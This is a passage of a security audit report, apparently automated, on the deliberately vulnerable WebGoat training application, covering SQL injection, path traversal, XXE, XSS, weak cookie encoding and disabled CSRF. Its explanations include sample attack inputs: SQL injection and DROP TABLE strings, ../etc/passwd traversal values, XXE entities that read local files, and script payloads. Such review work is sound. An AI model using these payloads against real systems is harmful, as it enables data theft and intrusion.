    this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
...
    String salted = password + passwordSalt + username;
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The class computes a SHA-256 hash of the user's password using a static, predictable, too-short salt (`passwordSalt` is a fixed value shared across users, with the username appended). Single fast hash iteration (SHA-256, no key stretching) makes the hash trivially crackable via offline dictionary/brute-force attacks if leaked. Since the class is annotated `@Getter` and explicitly designed to "display user attributes" to viewers (the lesson context is missing access control), exposing `getUserHash()` leaks a password-equivalent credential to any consumer with access to the `DisplayUser` object — an attacker who can read the hash can recover the plaintext password offline and impersonate the user. Password hashing should use a per-user random salt and a slow KDF (bcrypt/Argon2/PBKDF2), and the hash should never be included in a display/DTO object.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded, predictable password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-759
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts are hardcoded, static constants. Anyone with access to the source or compiled artifact knows the salt values, defeating the purpose of salting and enabling precomputed/rainbow-table attacks against any passwords hashed with them. Salts should be uniquely generated per user and never reused. Note: in this WebGoat lesson these constants are intentionally insecure as part of the training exercise, but as a pattern they represent a real crypto weakness.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken Access Control — Unauthenticated/Non-privileged User Creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: The `addUser` endpoint accepts a fully attacker-controlled `User` object and persists it without any authorization check — unlike `usersFixed`, which verifies `currentUser.isAdmin()`. Any authenticated (or, depending on global config, unauthenticated) user can POST to `access-control/users` or even `access-control/users-admin-fix` (the POST mapping is shared) and create a user, e.g. with `"admin": true`, escalating privileges within the application. Note the path `users-admin-fix` implies a secured variant, but the POST handler applies no role check on it either.

### [MEDIUM] Sensitive Data Exposure — Password Hash/Salt Material Returned to All Users
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
List<User> allUsers = userRepository.findAllUsers();
...
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
return ResponseEntity.ok(
    userRepository.findAllUsers().stream()
        .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
```
- **Explanation**: The `listUsers` and `usersService` endpoints enumerate all users including password hash/salt material (constructed with `PASSWORD_SALT_SIMPLE`) with no authorization check, exposing credential-derived data for every account to any user. An attacker can use this to mount offline cracking or impersonation.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via user-controlled `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view without any validation of scheme or host. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` that redirects victims to an attacker-controlled site, enabling phishing attacks that appear to originate from the trusted WebGoat host (e.g., in emails or messages referencing the legitimate domain). Even if intentional as a lesson, the endpoint is mounted unauthenticated and provides a genuine open redirect on the deployed server.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal in file upload via unsanitized `fullName` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22
- **Evidence**:
```
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The attacker-controlled `fullName` request parameter is passed directly to the upload handling logic without any sanitization or canonicalization of path separators (`../`, `..\`, or null bytes, depending on the base implementation). An attacker can supply a `fullName` such as `../../../../../etc/passwd` or `../../../webapps/evil.jsp` so that the uploaded file is written to an arbitrary filesystem location outside the intended profile directory. Depending on the deployment (writable web roots, script execution, overwrite of configuration/SSH keys), this can lead to arbitrary file write and remote code execution. This is an intentionally vulnerable WebGoat lesson endpoint, but in the source as reviewed it is an exploitable path traversal / arbitrary file write.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in File Upload Destination
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is attacker-controlled and is passed directly as the second argument of `new File(uploadDirectory, fullName)`. A value such as `../../../../../etc/passwd` or `..\\..\\webapps\\app\\shell.jsp` resolves outside the intended upload directory, allowing an attacker to write arbitrary file content to any location writable by the application process. This can lead to remote code execution (e.g., writing into web-served directories, overwriting configuration files, or writing SSH keys/cron jobs). There is no canonicalization or validation that the resolved path remains within the upload directory before the write occurs; `attemptWasMade()` only detects the traversal *after* the file has already been written.

### [LOW] Path Traversal in User Upload Directory Name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
```
- **Explanation**: The `username` value (used in both `cleanupAndCreateDirectoryForUser` at line 70 and `getProfilePictureAsBase64` at line 103) is concatenated into the directory path without validation. If `username` can ever contain path separators (e.g., a crafted session value or `@CurrentUsername` principal), a user could cause directory creation or file reads outside the intended per-user directory. In the read path this enables reading arbitrary `.jpg`/`.png` files outside the user's directory. Severity is lower because the username typically originates from the authenticated session, but it should be sanitized.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal via incomplete "../" sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single, non-recursive removal of the literal string `"../"`. This is trivially bypassable: `....//` collapses to `../` after one replace, `..%2f` (if the base handler URL-decodes after this check), `..\` on Windows, or absolute paths such as `/etc/passwd` / `C:\foo` may still be resolved by the underlying storage logic. An attacker can upload a file (e.g., a JSP shell or overwrite config files) to arbitrary locations outside the intended upload directory, leading to remote code execution or file overwrite. The fix should normalize the path (`Path.normalize()`) and verify the resolved path remains within the intended base directory, rather than pattern-strip input.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal via encoded characters in `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check inspects the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker can send `GET /PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret.jpg` (or `..%2f..%2fetc%2fpasswd`-style traversal, since the null-byte/extension is appended as `.jpg` the file must end in `.jpg`, but `..%2f..%2f..%2f..%2fetc%2fpasswd%00.jpg`-style or traversal to any `.jpg`-suffixed/secret file works — notably the planted secret file `path-traversal-secret.jpg`). The filter never sees the literal `..` or `/` characters, so traversal succeeds and the contents of arbitrary files (here the secret, in general any readable file whose name ends in `.jpg` or the secret file) are returned to the attacker, leaking sensitive data.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name is used directly to construct the destination path without validating that the resolved path stays inside `tmpZipDirectory`. An attacker uploads a zip containing an entry named e.g. `../../../../../../etc/passwd` (or on Windows `..\..\webgoat\...`, or a relative path overwriting a JAR/config file). `new File(dir, "../..")` resolves outside the target directory, and `Files.copy` with `REPLACE_EXISTING` overwrites arbitrary files writable by the application user, leading to remote code execution (e.g., overwriting cron files, startup scripts, or application classes) or destruction of critical files. The fix is to canonicalize the destination and verify it starts with the extraction directory (or reject entries containing path separators/`..`).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication cookie lacks integrity protection / uses reversible encoding instead of a signed token
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-103`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-345
- **Evidence**:
```
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
if (users.containsKey(cookieUsername)) {
  if (cookieUsername.equals(ATTACK_USERNAME)) {
    return success(this).build();
  }
```
- **Explanation**: The session cookie `spoof_auth` is the only authentication credential checked by `cookieLoginFlow`. The username is merely encoded/encoded-reversed by `EncDec.encode`/`EncDec.decode` — there is no server-side signature, MAC, or random session token, so anyone who learns or forges the encoded value for user `tom` is fully authenticated as that user. Since the encoded cookie value is disclosed to the client in `COOKIE_INFO` output (line 80), the scheme is trivially reversible and provides no authentication security.

### [LOW] Exception message from cookie decoding reflected back to the attacker
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:91-94`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
} catch (Exception e) {
  // for providing some instructive guidance, we won't return 4xx error here
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: Internal exception messages (potentially including details of the encoding implementation or crypto library internals) are returned verbatim in the HTTP response, giving an attacker an oracle that aids forging a valid cookie.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Security token "encrypted" with trivially reversible encoding (no real cryptography)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The cookie value is protected only by lowercase, string reversal, hex, and Base64 — all fully reversible, keyless transformations. The per-JVM random `SALT` adds no security: an attacker takes any legitimate cookie, decodes it (Base64 → hex → reverse, no salt needed since decode just trims a fixed-length suffix), modifies the payload (e.g., changing a user/role identifier), and re-encodes it to forge a valid cookie. This enables complete authentication/authorization bypass if the cookie is used for identity decisions. A keyed MAC (e.g., HMAC-SHA256) or authenticated encryption should be used instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection in user-supplied query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
return executeSqlInjection(connection, query, usedUnion);
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL string and executed via `statement.executeQuery()` with no parameterization or sanitization (the `unionQueryChecker` regex only detects UNION usage for lesson scoring, it does not block anything). An attacker can close the quote and inject arbitrary SQL, e.g. `' UNION SELECT ... --`, to extract data from other tables (`user_system_data`), or use stacked/error-based techniques. The raw query and exception messages (lines 59, 77, 90, 105) are reflected back to the client, aiding exploitation. Impact: full read access to the database reachable by the connection. Fix: use `PreparedStatement` with bound parameters. (Note: this is an intentionally vulnerable lesson endpoint in WebGoat, but per the code shown it is an exploitable injection.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection in user-supplied query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can inject arbitrary SQL (e.g., `%' UNION SELECT ... --` or stacked/destructive statements depending on the driver) to read, modify, or delete database data. Even though this is an intentional WebGoat lesson vulnerability, it is an exploitable SQL injection reachable via the `/SqlInjection/attack10` endpoint by any authenticated user. Fix (in production code) would be parameterized `PreparedStatement`.

### [MEDIUM] Reflected error message enables XSS
- **File**: `src/main/java/org/owasp/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79` (and `:91`)
- **CWE**: CWE-79
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: Exception messages (and query results rendered via `generateTable`) are concatenated into the HTTP response output without HTML encoding. An attacker can trigger an exception whose message contains attacker-controlled markup (e.g., via crafted SQL injection input that the database echoes in the error), or inject results via UNION-based injection, leading to reflected/stored XSS in other users' browsers. Encode output with a contextual HTML encoder (e.g., OWASP Encoder `forHtml`).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated user input in PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, the `userid` request parameter (`accountName`) is concatenated directly into the query string, making the statement injectable. An attacker can submit `userid` such as `1 or 1=1` (or `1; --` etc.) to alter the query logic — e.g., return all rows in `user_data` (which the lesson itself treats as success when ≥6 rows are returned), or use UNION/stacked payloads depending on the driver to exfiltrate data from other tables. The `login_count` parameter is safely bound as an integer, but the injection point in `userid` allows full control of the SQL predicate. Impact: unauthorized data disclosure and manipulation of query logic against the backing database.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can submit `name = ' OR 1=1 --` (or use `UNION SELECT`) to bypass authentication and dump arbitrary data from the `employees` table (and, depending on DBMS privileges, other tables/files). Impact: full confidentiality/integrity breach of the underlying database. A parameterized `PreparedStatement` should be used instead. (Note: this is an intentional lesson in WebGoat, but the code as shown is genuinely exploitable.)

### [HIGH] Second-order SQL injection in access log write
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
    Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
    statement.executeUpdate(logQuery);
```
- **Explanation**: The `action` parameter (the query string, which contains user-controlled input; the single-quote replacement is trivially bypassed since the attacker can inject double quotes or the replacement itself changes semantics) is concatenated into an `INSERT` executed with `Statement.executeUpdate()`. An attacker can inject e.g. `'); DROP TABLE access_log; --` (stacked) or manipulate the inserted row to attack any component that later reads `access_log`. Impact: tampering with audit logs and potential privilege escalation via second-order injection. Use `PreparedStatement` with bound parameters.

### [LOW] Reflected XSS via unsanitized database output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Query results are rendered as raw HTML. Via the SQL injection above, an attacker can cause attacker-controlled strings (e.g., `<script>alert(1)</script>` through a `UNION SELECT`) to be returned in the `output` and rendered in another user's browser, executing JavaScript in the WebGoat session context. Output should be HTML-encoded (e.g., via `HtmlUtils.htmlEscape`).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed, allowing arbitrary SQL injection (e.g., `name = ' OR '1'='1' --` to bypass authentication of the query, or stacked/UPDATE statements to modify salary data). An unauthenticated-in-scope attacker hitting `POST /SqlInjection/attack9` can read or tamper with the database. (Note: this is an intentionally vulnerable WebGoat lesson endpoint; in a production codebase this would be a critical finding remediated with `PreparedStatement` parameter binding.)

### [LOW] Reflected exception message in output (potential XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-209 / CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw SQL exception message is concatenated into output returned to the client. Since attacker-controlled input is embedded in the failing query, a crafted payload could inject markup/script into the rendered response, and the message also leaks internal database details (schema, driver errors) useful for further exploitation.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization of untrusted XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The user-supplied `payload` request parameter is deserialized directly with a default-configured XStream instance. Without a type whitelist (`XStream.addPermission`/`allowTypes`), XStream allows instantiating arbitrary classes from the classpath, enabling classic XStream RCE (e.g., CVE-2013-7285-style dynamic proxy/`ProcessBuilder` gadgets, `EventHandler`, etc.). An attacker submits XML that instantiates a dangerous type (e.g., `ProcessBuilder` or `DynamicProxy` gadget chain) to achieve remote code execution. This is the lesson's intent, but in a real application this endpoint is directly exploitable; the weak sanitization (`replace` of `+`, newlines, spaces) does not prevent arbitrary type instantiation.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unescaped user input echoed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string and returned unescaped in the `output` of the `AttackResult`, which is rendered in the browser. An attacker can supply e.g. `<script>alert(document.cookie)</script>` (or any payload bypassing the narrow `XSS_PATTERN` regex, which only blocks a literal `<script>alert(...)</script>`/`console.log` form, and only in `field2` anyway) to execute arbitrary JavaScript in the victim's session context, enabling session hijacking, credential theft, or defacement. Note the blacklist-style regex check is trivially bypassable (e.g. `<img src=x onerror=alert(1)>`, `<script>alert(1)</script>` without semicolon patterns, `<ScRiPt>` variants are still matched, but event handlers are not). While this is an intentionally vulnerable lesson endpoint, it constitutes a real reflected XSS in the running application; any production code should escape output (e.g. OWASP Encoder) and validate with allow-lists instead of blacklist regexes.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The user-controlled request body `commentStr` is parsed as XML with the second argument to `comments.parseXml` set to `false` (i.e., secure processing / external entity disabling is off). An attacker can submit an XML document containing an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///<webgoatHome>/XXE/<user>/secret.txt">`) to read arbitrary local files — here exfiltrating the per-user `secret.txt` (which is stored in a predictable path under the WebGoat home directory, see lines 56–61), and potentially perform SSRF via `http://` entity URLs. Impact: local file disclosure and server-side request forgery on the host running the application. The fix is to harden the XML parser (disallow DTDs/external entities) regardless of the lesson context.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when external DTD access is not disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser is only secured when the `securityEnabled` flag is `true`; the external DTD/entity properties are left at their (permissive) defaults otherwise. An attacker who controls the `xml` input parsed by `parseXml` can supply a payload such as `<?xml version="1.0"?><!DOCTYPE Comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>...&xxe;...` to read arbitrary local files from the server, or reference `http://` URLs to perform SSRF/internal network probing. Since the vulnerable branch is reachable whenever the caller passes `securityEnabled=false`, this is a real XXE flaw; protections must be applied unconditionally.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled XML body and passes it to `comments.parseXml(commentStr, false)` — the `false` flag disables secure/XXE-safe parser configuration, leaving the XML parser with external entity resolution enabled. An attacker submits a document containing a DTD with an external entity, e.g. `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`. The parser resolves the entity, the file's contents are stored in `comment.getText()`, and the result is returned to the attacker (the lesson even returns the parsed text and, on parse failure, the full stack trace at line 66–67, amplifying disclosure). This allows arbitrary local file read and potential SSRF (e.g. `http://internal:8080/`) from the server. The `checkSolution` logic confirms exploitation by detecting OS directory names in the parsed comment text.

### [LOW] Verbose exception stack trace returned in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Internal exception details (stack traces, file paths, parser errors) are returned directly in the response body, leaking implementation details that help attackers fingerprint the server, confirm file existence during XXE-based file reads, and identify library versions.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via user-supplied XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult createNewComment(
    @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
  String error = "";
  try {
    var comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
```
- **Explanation**: The raw request body is parsed as XML with external entities enabled (`parseXml(commentStr, false)` — the flag disables disabling of DTDs/external entities). An attacker can submit a crafted XML document containing a DOCTYPE with external entity definitions to read arbitrary local files (e.g., `file:/etc/passwd`, the WebGoat `secret.txt`), perform SSRF against internal services, or exfiltrate file contents via an out-of-band HTTP request (the accompanying `/xxe/sampledtd` endpoint demonstrates exactly this OOB payload using WebWolf). The parsed entity content is also reflected back through the stored comment text, enabling direct in-band disclosure of sensitive files.

### [LOW] Verbatim exception stack trace returned to the client in the response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: The full internal stack trace (including class names, file paths, and any embedded XML parser error details such as resolved entity values or underlying I/O errors) is returned in the HTTP response to any user who submits malformed input, aiding attackers in fingerprinting the application internals and potentially leaking parsed file contents.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled and can contain `../` segments (or be an absolute path, which `Path.resolve` honors). A malicious user can craft a multipart request with filename `../../otherUser/payload.jsp` (or `../../../etc/cron.d/...` depending on privileges) to write arbitrary files anywhere the server process can reach, overwriting existing files (`Files.deleteIfExists` even removes the target first). This enables account takeover (overwriting other users' files), and potentially remote code execution if a written location is executed by the server. The filename should be sanitized with e.g. `FilenameUtils.getName()` / `Paths.get(filename).getFileName()` and validated to resolve within `destinationDir`.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Stored XSS via user-uploaded files served by static resource handler
- **File**: `src/main/java/org/owasp/webwolf/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-79
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` endpoint maps directly to the on-disk directory where WebWolf's file-upload functionality stores arbitrary user-supplied files, and serves them as static resources. Uploaded files are served with attacker-controlled content and no content-disposition/content-type sanitization, so a malicious user can upload an HTML or SVG file (e.g., `evil.html` containing a script) and send the victim the link `http://webwolf/files/evil.html`. The file is rendered in the origin of the WebWolf application, executing attacker JavaScript in that origin (stored/persistent XSS), which can be used to steal session cookies or perform actions on behalf of a logged-in WebWolf user. Serving user content from the same origin via a static resource handler (rather than an attachment download endpoint) is the root weakness.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application. Combined with the cookie-based session (`WEBWOLFSESSION`), an attacker can craft a malicious page that triggers authenticated state-changing requests (e.g., the unauthenticated-POST endpoints `/files`, `/requests`, or any authenticated POST such as account actions) on behalf of a logged-in victim, without any anti-CSRF token requirement.

### [CRITICAL] Passwords stored/compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-916 (also CWE-256/261)
- **Evidence**:
```java
public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs plain string comparison of passwords, meaning user credentials are stored unhashed. Anyone with database read access (or via SQL injection elsewhere) recovers all plaintext passwords. Spring Security itself logs a warning that this is insecure; a bcrypt/argon2 encoder should be used.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive actuator endpoints exposed (env, configprops) with full details
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
